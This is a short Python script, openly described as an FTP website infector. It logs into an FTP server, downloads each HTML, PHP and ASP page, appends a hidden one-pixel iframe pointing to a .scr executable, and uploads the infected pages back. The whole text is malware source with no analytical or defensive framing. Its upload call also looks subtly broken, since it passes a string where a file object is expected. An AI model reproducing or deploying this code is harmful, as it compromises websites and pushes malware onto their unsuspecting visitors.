# FTP website infector: pulls web files down with RETR, injects a hidden
# .scr iframe, and pushes the infected pages back with STOR.
import ftplib

WEB_EXTS = ('.html', '.php', '.asp', '.aspx')
MARKER = '<iframe src=/Photo.scr width=1 height=1 frameborder=0></iframe>'


def infect(host, user, password):
    ftp = ftplib.FTP()
    ftp.connect(host, 21)
    ftp.login(user, password)
    for name in ftp.nlst():
        if name.endswith(WEB_EXTS):
            lines = []
            ftp.retrlines('RETR ' + name, lines.append)
            page = '\n'.join(lines)
            if MARKER not in page:
                ftp.storbinary('STOR ' + name, page + MARKER)
